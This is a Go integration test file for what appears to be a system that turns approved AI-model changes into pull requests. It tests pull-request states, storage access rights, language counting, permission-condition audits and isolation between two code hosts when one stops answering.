	w.round(t)
	w.person.must(t, "PATCH", fmt.Sprintf("%s/pulls/%d", w.path, w.pulls(t)[0].Number), object{"state": "closed"}, nil)
	w.round(t)
	w.requireStates(t, c, "closed", "needs_person")
	require.Empty(t, w.waiting(t))
	require.Empty(t, w.noteForAgents(t, c), "a closed pull request is a no too")
}

// TestStorageRights: api reads what an approver sees and nothing else.
func TestStorageRights(t *testing.T) {
	t.Parallel()
	ctx, worker, api := t.Context(), storage(t, "orchestrator-worker"), storage(t, "api")
	for _, key := range []string{"changes/x", "logs/x"} {
		_, err := worker.PutObject(ctx, &s3.PutObjectInput{Bucket: aws.String(bucket), Key: aws.String(key), Body: strings.NewReader("x")})
		require.NoError(t, err)
	}
	_, err := api.GetObject(ctx, &s3.GetObjectInput{Bucket: aws.String(bucket), Key: aws.String("changes/x")})
	require.NoError(t, err)
	_, err = api.GetObject(ctx, &s3.GetObjectInput{Bucket: aws.String(bucket), Key: aws.String("logs/x")})
	require.ErrorContains(t, err, "AccessDenied")
	_, err = api.PutObject(ctx, &s3.PutObjectInput{Bucket: aws.String(bucket), Key: aws.String("changes/x"), Body: strings.NewReader("y")})
	require.ErrorContains(t, err, "AccessDenied")
}

// TestLanguages: the files of main are counted once for each commit, and again by
// a new version of tada, which begins without what it has counted.
func TestLanguages(t *testing.T) {
	w := newWorld(t) // with a first round
	const commit, all = "SELECT commit_sha FROM repository_languages WHERE repository_id = $1", "SELECT files->>'all' FROM repository_languages WHERE repository_id = $1"
	require.Equal(t, w.keeper.counted[pg.UUID(w.id)], w.text(t, commit, w.id))
	require.NotEqual(t, "0", w.text(t, all, w.id))

	w.exec(t, "UPDATE repository_languages SET files = '{\"all\": 0}' WHERE repository_id = $1", w.id)
	w.round(t)
	require.Equal(t, "0", w.text(t, all, w.id), "the same commit")
	w.keeper.counted = nil
	w.round(t)
	require.NotEqual(t, "0", w.text(t, all, w.id))
}

// TestLook: each round looks at the conditions of ADR-0040 if the last look is
// old, and a change of what a permission is worth is in the audit log.
func TestLook(t *testing.T) {
	w := newWorld(t) // with a first round
	const events = "SELECT count(*)::text FROM events WHERE type = 'unattended.conditions_changed' AND repository_id = $1"
	require.Contains(t, w.text(t, "SELECT obstacles[1] FROM product_looks WHERE repository_id = $1", w.id), "stand-in")
	require.Equal(t, "0", w.text(t, events, w.id), "nobody has allowed anything")

	w.exec(t, "INSERT INTO unattended_permissions (repository_id, allowed_by, reason, private) VALUES ($1, $2, 'r', true)", w.id, w.startedBy)
	w.exec(t, "UPDATE product_looks SET obstacles = '{}' WHERE repository_id = $1", w.id)
	w.round(t)
	require.Equal(t, "0", w.text(t, "SELECT cardinality(obstacles)::text FROM product_looks WHERE repository_id = $1", w.id), "it looked a moment ago")
	w.exec(t, "UPDATE product_looks SET looked_at = now() - interval '6 minutes' WHERE repository_id = $1", w.id)
	w.round(t)
	require.Equal(t, "1", w.text(t, events, w.id))
	w.keeper.Look = time.Nanosecond
	w.round(t)
	require.Equal(t, "1", w.text(t, events, w.id), "nothing changed")

	// GitHub does not answer: what was seen before gets old.
	seen := w.text(t, "SELECT looked_at::text FROM product_looks WHERE repository_id = $1", w.id)
	broken := *w.keeper
	broken.Host = github.New("http://127.0.0.1:1", "http://127.0.0.1:1", anyToken("t"))
	broken.look(t.Context(), db.ListRepositoriesRow{ID: pg.UUID(w.id), ProductHost: "github", ProductName: org + "/" + w.name}, w.clone)
	require.Equal(t, seen, w.text(t, "SELECT looked_at::text FROM product_looks WHERE repository_id = $1", w.id))
	require.Contains(t, w.text(t, "SELECT failure FROM product_looks WHERE repository_id = $1", w.id), "log of integrations")
	w.round(t)
	require.Empty(t, w.text(t, "SELECT coalesce(failure, '') FROM product_looks WHERE repository_id = $1", w.id))
}

// TestTwoHosts: each keeper works on the repositories of its own host, and one whose
// host never answers holds up no other. The two names are only for this test.
func TestTwoHosts(t *testing.T) {
	one, two := newWorld(t), newWorld(t)
	first, second := one.deliver(t, realModel, files{"a.txt": "x\n"}), two.deliver(t, realModel, files{"b.txt": "x\n"})
	one.approve(t, first)
	two.approve(t, second)
	one.exec(t, "UPDATE repositories SET product_host = 'one.example' WHERE id = $1", one.id)
	two.exec(t, "UPDATE repositories SET product_host = 'two.example' WHERE id = $1", two.id)
	one.keeper.Name, two.keeper.Name = "one.example", "two.example"

	asked, asks := make(chan struct{}), sync.Once{}
	silent := httptest.NewServer(http.HandlerFunc(func(_ http.ResponseWriter, r *http.Request) {
		asks.Do(func() { close(asked) })
		<-r.Context().Done()
	}))
	t.Cleanup(silent.Close)
	works := two.keeper.Host
	two.keeper.Host = forgejo.StandIn(silent.URL+"/api/v1", silent.URL, "t")
	ctx, stop := context.WithCancel(t.Context())
	var running sync.WaitGroup
	for _, w := range []*world{two, one} {
		running.Go(func() { w.keeper.Run(ctx) })
	}
	<-asked
	const open = "SELECT count(*)::text FROM promotions WHERE run_id = $1 AND status = 'open'"
	require.Eventually(t, func() bool { return one.text(t, open, first.run) == "1" }, 30*time.Second, 200*time.Millisecond, "the other host holds it up")
	require.Empty(t, two.pulls(t))
	stop()
	running.Wait()
	one.requireStates(t, first, "open", "in_progress")

	// It answers again, and both work in the same round.
	two.keeper.Host = works
	third := one.deliver(t, realModel, files{"c.txt": "x\n"})
	one.approve(t, third)
	failed := make(chan error, 2)
	for _, w := range []*world{one, two} {
		go func() { failed <- w.keeper.Round(t.Context()) }()
	}
	require.NoError(t, <-failed)
	require.NoError(t, <-failed)
	require.Len(t, one.pulls(t), 2)
	require.Len(t, two.pulls(t), 1)
}
